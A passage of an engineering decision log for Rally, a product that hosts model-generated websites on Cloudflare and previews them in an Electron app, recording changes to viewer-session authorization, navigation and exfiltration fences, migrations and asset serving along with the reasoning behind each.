drift retains both fingerprints in Workers Logs without blocking viewer-code
minting. Concrete SQL and schema failures still surface their own errors.

### 2026-09-21 — Restore the published artifact-host migration receipt

**What changed:** ArtifactHostDO migration 1 is restored byte-for-byte, and a
test pins the implementation hash of every released artifact-host migration.
The explanation of the retained visibility columns now lives outside the SQL
statement whose bytes form the durable receipt. The runner also accepts the one
exact, schema-equivalent receipt emitted by the comment-only deployment.

**Why:** The authorization-latency change updated only a SQL comment inside the
already-released migration. Comments are part of the migration statement and
therefore part of its persisted implementation hash. Every pre-existing
artifact host consequently refused initialization with
`artifact_host_schema_hash_mismatch:1`, so opening its page surfaced the API's
generic 500 instead of minting a viewer code.

**Considered and rejected:** Rewriting production receipts, adding a new
migration to bless the changed hash, or disabling hash checks. None changes the
schema, and each would weaken or obscure the guard whose job is to detect
edited history. Restoring the published bytes repairs existing objects; naming
only the known equivalent receipt avoids stranding an object first opened
during the faulty deployment.

**Consequences:** Released artifact-host migration statements, including their
embedded comments, cannot change without failing the focused test. The one
compatible receipt is pinned alongside them, and every other mismatch still
fails closed. Explanatory updates belong outside those statement strings;
actual schema changes append a new migration.

### 2026-09-21 — Open once and trust the admitted viewer session

**What changed:** The desktop uses the first artifact-open response for its
initial preview instead of discarding that response's code and minting a second
one. Pop-out, browser, and a preview reopened after showing stored data still
mint fresh single-use codes. Access state is bound to its resource so an in-place
Channel switch cannot combine the previous result with the next opener. The open
service overlaps its independent profile, placement, and authorization reads,
while preserving the concealed authorization response when an auxiliary read
fails. Once the resulting viewer session is
redeemed, artifact requests validate that durable session locally rather than
re-running canonical resource authorization for the document and every asset.

**Why:** Production showed one preview serially paying 1,075 ms and then 252 ms
for two complete opens before navigation began. The first response already held
the exact URL and artifact identity the preview needed. After redemption, the
zero-duration visibility cache made every page request cross the same D1 and
Durable Object authorization path again, even though admission had just proved
access and the revocation walk already removes sessions when membership or the
login session ends.

**Considered and rejected:** A guessed visibility TTL would retain periodic
polling and merely choose how often the redundant authority path runs. Keeping
ArtifactHostDO warm, adding another cache service, or merging WorkspaceDO RPCs
would optimize around work the serving path no longer needs.

**Consequences:** A viewer session assumes resource access until explicit
revocation or its fixed 24-hour expiry. Resource-scope changes that do not yet
publish an artifact-session revocation therefore do not interrupt an already
open page. New revocation cases must extend the existing durable walk rather
than putting canonical authorization back in front of artifact assets.

### 2026-09-18 — The supervisor becomes inspectable

**What changed:** `ArtifactHostDO` extends `InternallyInspectableDurableObject`
rather than `MigratableDurableObject`, which gives it the shared raw-SQL
`runInspectionSql` the engineering MCP reaches through the private regional
bridge.

**Why:** `error_log` exists to turn "the page is broken" into something
pasteable, and until now only a work-stream-authorized product surface could
read it. The one object whose whole job is holding the serving-side truth was
the one an operator could not open.

**Considered and rejected:** A narrow read-only inspection method on this class
instead of the shared base, to keep `viewer_sessions` out of reach. Rejected
because the console's purpose is repair and a second, weaker SQL surface would
have to be maintained beside the one four other classes already share —
`docs/durable-object-sqlite.md` keeps exactly one intentional raw-SQL exception,
and adding a second shape to it is how that stops being true.

**Consequences:** The operator console can read and write this object's
database, viewer session digests included. A future change must not add a
credential *value* to this object's storage on the assumption that only Rally
code reads it. That console reads the same object the guest-viewer authority
below fences for product callers; the two are separate authorities and neither
substitutes for the other.

### 2026-09-17 — Admit artifact viewers through shared resource authority

Child-only guests need access to sites attached to their shared conversation,
while workspace-public parent visibility must not expose unrelated artifacts.
Opening and inspecting a site now use canonical resource authorization, and the
supervisor repeats that decision for viewer sessions. A failed authority check
cannot reuse an earlier allowed answer; the serving Worker handles unavailable
identity through its existing anonymous-serving policy. Public site behavior is
unchanged. Keep session revocation and resource exposure as separate authorities.

The open/error/data HTTP routes admit guest workspace relationships before the
existing resource proof. Using the member-only accessor rejected the guest before
that proof could run. The browser uses the existing external-navigation adapter;
no native preview or new site authorization layer is required.

### 2026-09-13 — The revision loop's import half is connected

**What changed:** `import_resource` branches on `generated_site` and
materializes the version's tree — `readArtifactVersionFiles` for the bytes, a
staged directory for the upload, `materializeTreeCommand` to move it into place,
`importTreeFailure` for the exit codes. All four already existed in
`site-import.ts`; nothing called them. The output reports `fileCount` beside the
directory root in `filePath`, and an import that omits `destinationPath` is
refused with the site's own publish path rather than placed automatically.

**Why:** Rally could publish a site and never edit it again. The import fell
through to the single-file path, which fetches the one object at the resource's
`content_ref` — for a site that is the manifest, so a run asking for its own
source received the JSON index of it. The only revision left was to rewrite the
site from memory and republish, which keeps the URL but is not a revision of
what is being served: every unremembered detail silently disappears from the
next version. The tool description, `docs/agent-tools.md`, and the sites skill
had all specified this behavior; only the caller was missing.

**Considered and rejected:** *A separate `import_site` tool*, which would split
one question — put this resource in my workspace — across two names the model
has to choose between, when the existing schema already carries a directory
destination and a whole-tree `overwrite`. *Defaulting a site to
`.rally/resources/<id>/resource`*, which materializes a tree at a path that
cannot be republished, so the first thing the run learns about its site is a
path that mints a second one.

**What a future change has to respect:** the import is whole-tree replacement
and the publish path is the identity. Anything that changes where a site
materializes has to keep those two the same path, or a revision becomes a fork
with a live URL pointing at the version nobody edits. Two orderings inside it
are load-bearing, both found in review: a refusal is raised before the durable
`planned` row, because the next acquisition reads any import row that is not
`completed` as a revoked resource and replaces the sandbox — so a call that
changed nothing would cost the work stream its files; and the destination is
renamed aside rather than deleted, because `rm -rf` followed by a move that
fails had already destroyed the tree it was replacing, local edits included.

### 2026-09-12 — Inspect artifacts without creating navigation grants

**What changed:** Data and error reads now use a shared authorized resolver
instead of the complete navigation flow. The resolver retains the registry and
parent visibility checks, while navigation alone performs the profile read,
hostname migration, and single-use-code creation.

**Why:** Inspection was paying for those navigation-only operations despite
never redeeming the resulting code; this showed up on the artifact data and
error-read path as avoidable latency and unused viewer grants.

**Considered and rejected:** Skipping authorization or caching visibility was
rejected because each inspection must ask the current parent authority.

**Consequences:** Only `open` may create a viewer session or migrate a hostname.
Any future operation that needs either effect must go through `open`; inspection
callers must stay on `resolveAuthorized`. Expired viewer sessions are therefore
pruned on navigation rather than on inspection, which creates no sessions to
consume them.

Shipped in #731.

### 2026-09-12 — Overlap independent artifact asset writes

**What changed:** Asset writers now share the platform's six-connection ceiling,
stop claiming new assets after a failed write, and all settle before the manifest
is written.

**Why:** Serial R2 writes made multi-file publication pay every asset's network
latency in succession. Independent versioned asset keys do not need that
serialization.

**Considered and rejected:** Unbounded fan-out was rejected because it would
only queue inside the platform; early manifest publication was rejected because
it could expose an incomplete version.

**Consequences:** Six is a conservative whole-upload worker budget derived from
Cloudflare's per-invocation header-phase connection ceiling; it is neither a
hard transfer cap nor an account-wide limit. Any writer added to this path runs
beside five siblings and must settle before the assets-before-manifest barrier
can continue.

Shipped in #732.

### 2026-09-11 — A link in a site preview leaves through the person who clicked it

**What changed:** `confineToArtifactOrigin` now takes a link-handoff capability
and decides with it. An off-origin navigation is still never followed in place,
but under transient user activation it is handed to the default browser instead
of dropped — for both artifact surfaces, and for a `target="_blank"` link, which
leaves through the same gate without a second window being made — or, when it
points at the site's own origin, is shown in the surface already open. The
departure spends the activation, so one press admits one departure, and a
committed main-frame navigation drops it, so a press belongs to the document
that received it. Activation is
reconstructed per surface in the main process from Electron's `input-event`
stream, because nothing tells the main process about activation when a
navigation starts. Redirects and schemes outside the process's `http(s)` policy
are refused whatever the activation says, and spend nothing.

**Why:** The previous rule refused every off-origin navigation and handed it
nowhere, so a dashboard full of links was a page whose links did nothing at all
and the only recourse was to copy a URL out of a view that cannot be selected
from. That cost was accepted on the reasoning that the URL is model-composed and
handing it over makes Rally perform the exfiltration the egress fence exists to
prevent. That reasoning is still right about the *unattended* case and is what
the gate keeps: nothing reaches the browser without a press, so no timer, no
`onload`, and no cursor passing over the page gets there. It was never a
complete defence of the attended case — a person cannot read where a link points
before following it — and paying for a partial defence with every working link
was the wrong trade once sites became something people are meant to use.

**Considered and rejected:** Opening every off-origin navigation, which is the
simple reading of the request and removes the fence entirely: a page could then
send itself away with nobody present, which is the one case the gate is cheap to
keep closed. Treating activation as a five-second window of permission rather
than something a departure spends, which was the first shape written here and
was wrong in a way worth recording: `window.open` is called per invocation, so a
page answering one click with a loop would have put an unbounded number of URLs
— and so an unbounded amount of what it can see — through the system opener,
out of a press the person thought followed one link. Letting a press outlive its
document, which was the same mistake in the other direction: a same-origin
navigation does not spend the activation, so a click on an ordinary in-site link
stayed live into the next page, whose `onload` could spend it on a destination
nobody saw — an unattended handoff, which is the one thing the gate exists to
refuse. Dropping a same-origin `target="_blank"` link, which left an ordinary
class of in-site links doing visibly nothing; handing it to the browser instead
was rejected because a protected site opened there carries no viewer session and
answers 401. Accepting every representation of a press — `mouseUp`, `keyUp`,
`char`, `touchStart` — which armed on a press begun off this surface and on a
touch the person went on to cancel, making the boundary wider than the rule it
claims to reconstruct. A confirmation dialog showing the destination, which does close the
attended case — the only thing that does — but puts a modal in front of every
link on a dashboard; it remains the upgrade if a leak through a click ever
stops being theoretical. Honouring activation on `will-redirect`, which hands
the gate back to the page, since a model-authored handler answers requests on
this origin and can redirect a same-origin click anywhere.

**Consequences:** Deciding and spending are one step — `decideArtifactNavigation`
takes a `takeActivation` callback rather than a boolean — because a caller handed
a boolean can forget to consume it, and the failure that follows is silent and
unbounded. The five-second lifespan is transcribed from Chromium's
`blink::UserActivationState::kActivationLifespan` rather than chosen here, so
Rally and the page agree about when somebody is acting; a different span would
make them disagree and is not a free number to change. The gate is only as good
as the input stream feeding it — a new artifact surface that forgets
`artifactLinkHandoff` gets an activation that never fires, so every link on it
silently stops working, which the wiring test is there to catch. Anything that
widens this further has to say, as the invariant now does, what it closes and
what it does not.

### 2026-09-11 — The page's corner is the pane's, and the pane's host decides it

**What changed:** The renderer reads the corner it drew on the pane and sends it
with the presentation; the controller applies whatever it is given. The pane
rounds only its bottom pair, and only under `.resource-lightbox`, so a pane in
the plain rail states no corner and gets a square view. The main process holds
no radius of its own.

**Why:** The view reaches the bottom corners of the dialog holding it, and CSS
cannot round a native view: square there, the page squares off a frame that is
round, with the dialog's own curve and shadow visible around it as a notch.
Getting there took two wrong turns worth recording. First the view was rounded
uniformly to the lightbox's radius, which also rounded the top corners against
the header. Then it was left square on the reasoning that a square view covers
the curve rather than spilling past it, which is true and is exactly the defect.
The constant that survived those rounds was still wrong in a third way: it
assumed the lightbox, and `SiteResourceDetail` also renders in the plain
inspector rail, where the pane draws no corner and a rounded view would show
four notches against a square pane.

**Considered and rejected:** Keeping the radius in the main process and scoping
the stylesheet to both hosts, which leaves two answers to one question and
requires the main process to know which surface it is drawing into. A smaller
radius to shrink the top wedge: the bottom would then stop matching the dialog
and leave a sliver of frame showing. Extending the view's rectangle upward to
hide its top corners behind the header: the view composites *above* the DOM, so
it would cover the header rather than tuck under it.

**Consequences:** Electron still takes one radius for all four corners, so a
rounded pane shows a wedge of the dialog's surface where the page meets the
header; that is the closest the platform allows. Any new host for this detail
gets the corner it draws, with no main-process change. The stylesheet test pins
the dialog's radius to the pane's bottom pair, and asserts the main process
names no radius at all.

### 2026-09-10 — The page is the whole surface, and its controls are the header's

**What changed:** The detail no longer draws a panel switch, a kind line, or a
row of actions. Its four controls (stored data, pop out, copy public link, open
in browser) are icon buttons portalled into whatever header the host is already
drawing, through a slot the rail now offers any detail. Stored data is a toggle
that replaces the page rather than a peer of it, and the pane is full bleed: no
border, no corner, no gutter, flush to the lightbox's own edges. The error log
is gone from the client. What rounds the composited view moved twice more after
this; the entry above is the shipped answer.

**Why:** Everything Rally drew around the page was a second frame inside the
lightbox's, and everything it drew above the page competed with content the
model authored. A reactive artifact is the one resource whose detail *is* the thing
itself, so the chrome belongs where the surface already keeps chrome. Two
defects only visible in a window came out of it: an icon-only action is
unreadable without its tooltip, and every tooltip in this lightbox was opening
behind it at `z-index: 1000` against the lightbox's 1001, so they were present
in the DOM, findable by a test, and invisible to anyone hovering. The data
toggle also had no pressed state, because `.icon-button` had never had one.

**Considered and rejected:** Hoisting the detail's state into the rail so the
rail could draw the buttons itself, which spreads one detail's logic across two
components and grows the rail by a branch per kind of resource. The slot gives
the rail one capability and no knowledge of any detail. Also rejected: keeping
the error log behind the new toggle, which is the panel-among-panels shape this
change exists to remove.

**Consequences:** **A site's thrown errors are no longer visible anywhere in the
client.** The supervisor still records them and `GET` still serves them; nothing
reads it. Bringing them back should not restore a permanent tab: the surface
that fits is one that appears only when the log is non-empty. A detail that
wants header actions must be rendered inside `DetailHeaderActionsHost`, and a
host that forgets the slot silently gets no actions rather than a fallback
layout. The view's corner is now pinned to the lightbox's radius, so restyling
that dialog means moving the constant with it.

### 2026-09-10 — The site detail wears the shell's design, and the view is rounded

**What changed and why:** The detail drew the pre-rewrite look because it
renders through a portal, where none of the shell's scoped rules apply: a tab
strip of outlined buttons, a bordered card per thrown error, and its own copy of
the resource title under the header that already carried it. It now uses the two
unscoped grouping primitive (`InsetSurface`), carries no
title of its own, and puts Pop out, Copy public link, and Open in browser in one
chrome row beside the panel switch instead of a row of buttons under the page,
where they read as part of the artifact rather than as Rally's. The pane takes
the whole lightbox body rather than ending halfway down it.

`ArtifactViewHandle` gained `setBorderRadius`, applied once at creation. A
`WebContentsView` composites above the DOM and CSS cannot clip it, so the
rounded pane was drawing its own corners around a square page. The corner is set
on the view rather than sent with the bounds because bounds are recomputed on
every scroll frame and the corner is a property of the surface, not of a layout.
Where the number itself comes from moved after this; the 2026-09-11 entry above
is the shipped answer.

**Consequences:** The number lives in two places that cannot import each other,
the main process and a design token, so `app.css.node.test.ts` pins them
together; moving one alone fails there rather than showing up as a hairline
around a page. The panel switch is a group of toggles, not a tab list, so a test
that queries it by `role="tab"` is querying something this detail no longer
claims to be.

### 2026-09-04 — Host site details in the resource lightbox

**What changed and why:** Parking the right sidebar must not send generated-site
manifests through file conversion. Citation and artifact clicks now open the
same dedicated SiteResourceDetail in a lightbox, preserving the native isolated
viewer, fresh access codes, data, logs, and pop-out behavior. File conversion is
not a fallback for a site. Nested dialogs/menus hide the native preview; closing
them restores its clipped viewport. Route changes tear it down.

**Consequences:** The viewer still owns no shell rail. Earlier references below
to the rail describe its original host, not a current navigation entry point.

### 2026-09-02 — Preview teardown asks whether its surfaces still exist

**What changed:** `ArtifactViewHandle` and `ArtifactHostWindow` gained a
`destroyed()` predicate, and `ArtifactPreviewController` consults it before
detaching, closing, laying out, or presenting.

**Why:** Quitting with an artifact open in the rail crashed the app instead of
quitting it. `electron-updater` closes every window to install; the window's
`closed` handler then tore the preview down, and reading `contentView` off a
window Electron had already destroyed threw `TypeError: Object has been
destroyed` from inside an event handler — which the main process reports as an
uncaught exception dialog. The teardown was correct about *what* to clean up and
wrong about *when* it was still possible.

**Considered and rejected:** Tearing down on `close` instead of `closed`, which
would run while the window still exists — but `close` is cancellable and can
fire more than once, so the preview would be destroyed under a person who then
kept the window. Wrapping the teardown in `try`/`catch` would hide the same
class of ordering bug everywhere else it occurs. Guarding inside the Electron
adapter in `index.ts` would have worked and been untestable: this module holds
no `electron` import precisely so its decisions can be unit tested, and *when a
surface may be touched* is a decision.

**Also:** `present()` discards a view whose contents closed themselves before
deciding whether to reuse it. Reuse was keyed on the artifact ID alone, so a
page that called `window.close()` left a dead handle that the next presentation
of the same artifact would keep — compositing nothing while reporting success,
which the rail reads as a live preview and so renders no fallback over the blank
pane. Found by review.

**On the tests:** a disjunctive lifetime check reads as covered while half of
it is dead, so each half is falsified separately where it can be. In `destroy()`
both halves are load-bearing — they gate different actions on objects that die
independently — and each has its own test. In `applyBounds()` only the view half
is falsifiable: Electron destroys a window's views with it, so a destroyed
window implies a destroyed view and the window half can never be the one that
returns. It is kept as the statement of what `contentSize()` needs, not as
tested behaviour. Both gaps came out of review; the first round shipped one
combined test and claimed more than it proved.

**Consequences:** The lifecycle is now part of the two interfaces, so any future
host or view implementation has to answer for it. A destroyed window is asked to
detach nothing, because destroying it already destroyed its children; the view
is asked separately, so one that closed itself is still detached from the live
window holding it. Closing the preview over IPC also stops dropping the
controller from the per-window map, which was adding a second `closed` listener
to the same window on every subsequent presentation.

### 2026-09-02 — A cancelled detail cannot resurrect its preview

**What changed:** The live-site detail now checks its ownership again after a
navigation access mint settles and before asking Electron to present the native
preview. It also carries the artifact ID and URL from the same mint into preview
and pop-out requests. Regression tests hold a mint across unmount to prove no
late presentation and reject an identity/URL pair from different mints.

**Why:** Switching work streams closes the preview while the old detail unmounts,
but minting the preview's single-use access URL is asynchronous. When that mint
finished after cleanup, the continuation still called the main process and
created the old stream's site view with no mounted component left to close it.

**Considered and rejected:** Closing every preview a second time after minting
would still let stale artifact content appear briefly and could close a newer
detail's valid preview. The cancelled owner instead never presents.

**Consequences:** Every asynchronous step before native presentation must keep
the detail's cancellation fence, and every privileged navigation request must
carry identity and URL from one access response. Work-stream switches can no
longer leave an old site composited over the newly selected feed or rely on
React effect timing to preserve the artifact storage boundary.

### 2026-09-02 — Published sites get complete social previews

**What changed:** Site publication now normalizes a title, description, and
local preview image into the version manifest, generating a deterministic
1200×630 Rally card when the page did not supply usable artwork. The serving
Worker injects canonical Open Graph and Twitter/X metadata into successful
current HTML and gives the preview image URL an artifact-version query. The
site-building skill now tells the model to author a specific title,
description, and `social-preview.png` rather than relying on the fallback.

**Why:** Making the stable URL publicly readable removed the authentication
failure that blocked crawlers, but public HTML alone produces a weak or empty
unfurl when the generated page omitted metadata or a share image. The publish
boundary already has every file and a bounded input, so it is the one place
that can fill the contract once instead of making every crawler request derive
it again.

**Considered and rejected:** A dedicated public `__rally` preview route would
make an immutable-looking image URL, but it would run before an active site's
model-authored viewer guard and could disclose artwork from a protected site.
Buffering active responses would make arbitrary handler output a memory cost;
they use the runtime's streaming HTML transform instead. Always using the
generated Rally card would be simpler, but would discard the subject and visual
language the author still has in context.

**Consequences:** Newly published versions unfurl without requiring every model
to remember the protocol, while authored metadata wins in the served head.
Existing manifests stay valid because `socialPreview` is optional; an unchanged
republish detects a legacy manifest and deliberately mints the preview-bearing
version instead of taking the ordinary content-deduplication return. Protected
sites still return their guard response to anonymous crawlers and keep their
image behind the same handler. A future change must not move the image onto a
platform route unless that route can prove the same per-site access decision.

### 2026-09-02 — Sites become public by default; protection becomes active code

**What changed:** Artifact `GET` and `HEAD` requests now serve the current site
without a Rally session. Cross-site and metadata-free reads are forced
anonymous even if they carry a cookie; same-origin requests and top-level
navigations receive trusted viewer headers only after a valid Rally session is
checked. The site-building guidance now says that a protected site must be
active and reject requests without `x-rally-viewer-id` before routing or serving
assets. Anonymous unsafe methods remain session-gated, public responses opt out
of search indexing, and the rail action names what it copies: **Copy public
link**.

**Why:** The stable URL is a product output intended to open in browsers and
unfurl in crawlers. Requiring every reader to enter through Rally made copied
links return 401/403 and made social previews impossible. A static page cannot
make an authorization decision, so claiming platform privacy for every site
also prevented the author from choosing the public behavior the URL implied.

**Considered and rejected:** Making every request anonymous would discard useful
member attribution for polls and sign-ups opened inside Rally. Trusting a
cookie on arbitrary cross-site reads would let a sibling artifact exercise a
handler as the victim because all artifact hosts are same-site. Keeping static
sites session-gated while publicizing active sites would invert the natural
default and leave crawlers unable to read the most common site type.

**Consequences:** Existing static and active sites are publicly readable. A
protected site is an explicit active application boundary, not an unguessable
URL: its first operation checks the Rally-injected viewer id on every route.
Unsafe cross-origin requests remain refused, public reads never receive a
viewer identity, and all responses retain the platform CSP and security
headers. Historical-version mounts remain session-gated because an old active
version cannot run its protection guard, and a stateless active site returns
503 rather than exposing assets when its handler cannot run. The readable
hostname is not treated as secrecy; its finite vocabulary is accepted because
the content is public, while `noindex` avoids turning sharing into search
discovery.

### 2026-09-02 — Pop-outs keep artifact content below the window controls

**What changed:** The desktop artifact pop-out now uses Electron's compact
native title bar instead of extending model-authored content into a hidden inset
title area.

**Why:** Artifact pages own their complete document and have no Rally layout
contract. A page whose navigation begins at the top edge therefore rendered
under the macOS traffic lights, obscuring both the site's title and the window
controls. Reserving the space in the window is the only fix that applies to
every existing and future artifact without rewriting its content.

**Considered and rejected:** Injecting padding or CSS into the artifact would
alter model-authored layout and could be undone by the page; wrapping the page
in Rally renderer content would cross the isolation boundary that keeps remote
artifact code out of the application DOM. A native title bar already owns the
controls, shows the bounded artifact title, and keeps the content surface
unchanged.

**Consequences:** Pop-outs gain a small native title area, and artifact content
starts below it on macOS. The embedded rail preview is unchanged because it has
no native window controls.

### 2026-09-02 — The redeem bootstrap keeps its same-origin identity

**What changed:** The Rally-authored `/__rally/open` bootstrap now carries
`Referrer-Policy: same-origin`; artifact documents, errors, and every other
response keep the default `no-referrer` policy.

**Why:** A production Electron trace showed the bootstrap reaching the artifact
Worker and preserving its one-time code, then Chromium submitting the
same-origin redeem form with `Sec-Fetch-Site: same-origin` but `Origin: null`.
The fetch-metadata fence correctly rejected that opaque origin with 403, so the
rail rendered the neutral "Open this from Rally" page instead of the artifact.
The `null` was produced by the bootstrap response inheriting the artifact
page's `no-referrer` policy.

**Considered and rejected:** Relaxing the origin mismatch check would admit an
opaque initiator wherever fetch metadata happened to say same-origin; moving the
code into a query parameter would put it in Cloudflare request logs; and
changing the policy on artifact content would weaken a protection unrelated to
redemption. Replacing the native form with `fetch()` would preserve a real
Origin under `no-referrer`, but it would make the bootstrap script reproduce the
navigation and neutral-error behavior the form already supplies. The bootstrap
is Rally-owned, has one same-origin form action, and never exposes its fragment
in a Referer, so giving only that response a same-origin policy is the smaller
and cheaper-to-reverse repair.

**Consequences:** Chromium-based Rally surfaces can redeem the single-use code
and receive their viewer cookie. Only the bootstrap path can be sent as a
same-origin referrer, while the fragment proof remains client-only and the
resulting artifact page continues to send no referrer. Unit and route-level
regressions lock both the policy split and refusal of the production
`Sec-Fetch-Site: same-origin` plus `Origin: null` pair.

### 2026-09-01 — Review closes navigation, retry, and local-setup gaps

**What changed:** Artifact surfaces now fence redirects as well as ordinary
navigations, initial preview loads share one abort-aware result across concurrent
presenters, and failed pop-out loads close. Public host parsing is total, desktop
host admission accepts only the two artifact label shapes, platform D1 is part of
fresh local migration setup and the runtime binding contract, and publication
reserves a new hostname before mutating the resource row.

**Why:** Review found three failure windows hidden by individually reasonable
steps. Handing artifact contents from the global fence to the origin fence also
handed redirects over, but the origin fence only listened for navigation. An
Electron `loadURL()` promise reports `ERR_ABORTED` when the bootstrap starts its
intended redemption POST, so treating every rejection as terminal can destroy a
healthy rail while a second caller has already reported success. And reserving a
hostname after a resource swap lets a D1 outage make the retry's equal-content
path return the previous artifact version. The local binding also existed before
its separate migration chain ran, making fresh development fail only at first
use.

**Considered and rejected:** Restoring the global artifact block would break the
same-origin redemption again; ignoring all `loadURL()` failures would restore
blank DNS/TLS views; moving the resource row before reservation would preserve a
retry trap; and teaching the regional migration discovery about a shared chain
would blur the deliberate regional/platform ownership boundary.

**Consequences:** Both navigation event types stay under the artifact-origin
owner; concurrent presentations agree on initial-load success; `ERR_ABORTED` is
the one non-terminal Electron load result; fresh local setup applies the shared
schema into both region state directories; and browser-local data under a legacy
UUID origin is intentionally not migrated to its readable successor.

### 2026-09-01 — Readable origins use a content-free platform route index

**What changed:** New and existing generated sites receive a deterministic
four-word public hostname of the form
`<stub>-<region>.rallyusercontent.com`. A dedicated platform-shared D1 database
reserves `(region, hostname_stub)` permanently and resolves it to the existing
UUID-addressed `ArtifactHostDO`; legacy UUID hosts remain valid.

**Why:** UUID origins made a generated site look like infrastructure rather than
something a person could recognize or share. The established stub generator
already provides the product's readable naming vocabulary, but a workspace-local
registry cannot prevent two workspaces choosing the same public origin.

**Considered and rejected:** R2 was considered as the route index, but a
point-read D1 table is cheaper for this read-heavy workload and gives the
allocator atomic uniqueness constraints. Reusing either regional product D1
would make one region authoritative for the other; duplicating rows would allow
the two allocators to collide. The chosen shared D1 stores only the opaque stub,
region, artifact UUID, and creation time—not workspace identity, content, viewer
identity, or session state.

**Consequences:** `*.rallyusercontent.com` must exist as one proxied wildcard DNS
record before either artifact Worker is promoted. Deployments promote the
backward-compatible serving Worker before the API begins minting stub origins.
Hostname rows are permanent tombstones, while all authorization, content,
sessions, Durable Objects, and R2 bytes remain in the workspace's region.

### 2026-09-01 — Archive determinism uses the ZIP calendar, not a UTC instant

**What changed:** Directory archives pin every entry to local-calendar
`1980-01-01 00:00:00`, the earliest DOS timestamp ZIP can encode, rather than
passing the UTC instant for that date to the encoder.

**Why:** `fflate` validates and serializes ZIP timestamps through local calendar
fields. West of UTC, the UTC instant was still `1979-12-31` locally, so archive
publication threw `date not in range 1980-2099` even though the intended date
looked valid in source.

**Considered and rejected:** Moving to a later UTC instant would hide the
timezone conversion only for some offsets and make the chosen date arbitrary.

**Consequences:** Every timezone encodes the same DOS calendar fields and
therefore the same archive bytes; unchanged republish deduplication remains
stable.

### 2026-09-01 — `ASSETS` becomes an exported entrypoint, because nothing else crosses

**What changed:** The `ASSETS` binding is now `ArtifactAssetLoopback`, a
`WorkerEntrypoint` exported from both the API Worker and the serving Worker and
minted per artifact version through `ctx.exports`. A Rally-authored wrapper
inside the isolate accepts the relative string the contract promises. A
stateless active site's module is now imported by a Rally entry module rather
than run directly, so both modes build the same env.

**Why:** The facet ran with an empty env and the loader path passed a plain
object carrying a `fetch`. Both were broken: the first left `this.env.ASSETS`
undefined, and the second threw `DataCloneError` on the first request, so every
**active** site — stateless and stateful alike — failed on any path its model
did not hand-write. Only static sites worked. The loader path had no test of any
kind, which is why the second half went unseen; it has one now, and the facet
fixture serves its own page through the binding instead of a hand-written
`Response` that proved the routing and hid the binding.

The repair is not obvious and the three obvious attempts all fail, so they are
recorded rather than left for the next person: a plain `{ fetch }`, an
`RpcTarget`, and the R2 bucket itself each fail with `DataCloneError`, because
the loader serializes env values. Cloudflare's own `cloudflare-os` hit this and
documents it in the same words; the `ctx.exports` loopback is their pattern.

**What a future change has to respect:** the entrypoint stays exported from
*both* entries, because `ctx.exports` is the running Worker's own exports; its
method surface stays one `fetch`, because it executes with that Worker's full
env and the props are the only thing scoping it to one artifact; and the
in-isolate wrapper stays, because the string form is a published contract that a
stub cannot satisfy on its own. The cost accepted here is a hop per asset back
into the exporting Worker, on top of the per-request supervisor hop that
`VISIBILITY_CACHE_MS` already implies — the alternative, serving assets in
Rally's layer before model code, was rejected because it takes route precedence
away from the model and deletes the server-side data read the skill teaches.

### 2026-09-01 — Review triage: drop the quota leftover, correct three claims

**What changed:** Removed the facet host's `rallySize`, and corrected three
statements in this document that no longer matched the code.

**Why:** Review found that a 100 MB write ceiling could not be enforced from a
host that composes the model's class — artifact code writes through its own
native `ctx.storage` handle during any method, GET included, so the threshold
could be crossed by an unbounded amount before any check ran, and refusing the
*next* request would have blocked reads without restoring the bound. The
promise was dropped rather than reworded, but its read stayed behind as an
unreachable RPC method on a security boundary; it is gone now, and this
document's RPC list no longer names it.

The other two are the more instructive kind. The fetch-metadata rule shipped
classifying on `Sec-Fetch-Mode`/`Sec-Fetch-Dest` after review showed
`Sec-Fetch-Site: none` misses link clicks and redirects — but this document was
left describing the rule the code had *stopped* applying, which is worse than
either version alone, because the next reader would have trusted it. And the
off-origin navigation refusal was written as though it were a property of the
fence rather than of the desktop container: CSP has no directive over where a
document navigates itself, so in a plain browser tab the channel is open. A
future change must respect that this is deliberately two claims — no off-origin
*fetch* anywhere, no off-origin *navigation* in Rally's own surfaces — and not
collapse them back into one by adding a header that appears to cover both.

### 2026-09-01 — The publish, serving, and facet layers land

**What changed:** Directory publishing, the artifact serving Worker with its
three fences, `ArtifactHostDO` and its facet data plane, the read-only SQL
admission, and the access-revocation workspace hop.

**Why:** The document pipeline shipped and immediately exposed its boundary —
the model writes excellent HTML and the only exit made it a text resource. The
gap was never generation; it was hosting, and Cloudflare's Worker Loader is
exactly the missing piece: model-written code executed at request time in a fresh
isolate with capability-based sandboxing, no deploy pipeline and no per-artifact
Cloudflare resources.

At that release, four decisions were recorded. The first—**the artifact id is
the hostname label**—was superseded by the readable-origin entry above; the
remaining UUID-addressed supervisor identity is still why the serving Worker can
reach the right object after the platform lookup. The original reasoning was:
the serving Worker could reach the right object holding
nothing but a `Host` header; an earlier draft minted short labels from a regional
allocator and rejected "addressing by artifact id" along with the
hostname→id index it was actually arguing against — the id needs no index because
the host *was* the id, and a UUID is region-wide unique for free. **The host class
composes the model's class rather than extending it**, because a subclass would
put Rally's method names in the model's namespace and win every collision, and
`query`/`describe`/`page` are exactly what a model names its own SQL helpers.
**Read-only is enforced on the statement, not by the transaction**, because
caller SQL can commit mid-payload and leave the writes behind. **The artifacts
hop hangs off the workspace**, not the work stream, because `artifact_registry`
lives in WorkspaceDO and only the object holding a list can name its children.

What was rejected: a dedicated `publish_site` tool (a tenth family member whose
rules would be identical to the ninth's, added to carry parameters the file-layout
contract deletes); a mode parameter (it can disagree with the files); tar.gz for
archives (the engineer's default, losing to a recipient who can double-click a
zip); and an `<iframe>` for the rail preview (it would widen the renderer CSP to a
wildcard artifact host and graft remote model-authored content into the
application DOM).

**`ASSETS` is an RPC stub, and it cannot be anything else.** A dynamically
loaded worker's `env` is a plain object whose values the loader *serializes*,
and it rejects a value carrying a function with `DataCloneError` — a plain
`{ fetch }`, an `RpcTarget`, and an R2 bucket binding each fail, and the first
of those shipped and threw on the first request of every active site. What
crosses is a stub minted from `ctx.exports`, an RPC reference to a real
exported entrypoint. `ArtifactAssetLoopback` is that entrypoint; it holds the
bucket in the Worker that exports it and hands the isolate a reference that can
read one version's published files and nothing else. It is exported from
**both** entries — the API Worker mints it for a facet, the serving Worker for a
loader isolate — because `ctx.exports` is the running Worker's own exports.

**A stub's `fetch` is the runtime's Fetcher, so the string form needs a
wrapper.** The declared contract is `fetch(request: Request | string)`, and the
skill teaches `env.ASSETS.fetch("/signups.json")` for reading a published data
file server-side; a stub throws `Invalid URL: /signups.json` on that, in the
caller, before the stub is dialled. So a Rally-authored wrapper runs *inside*
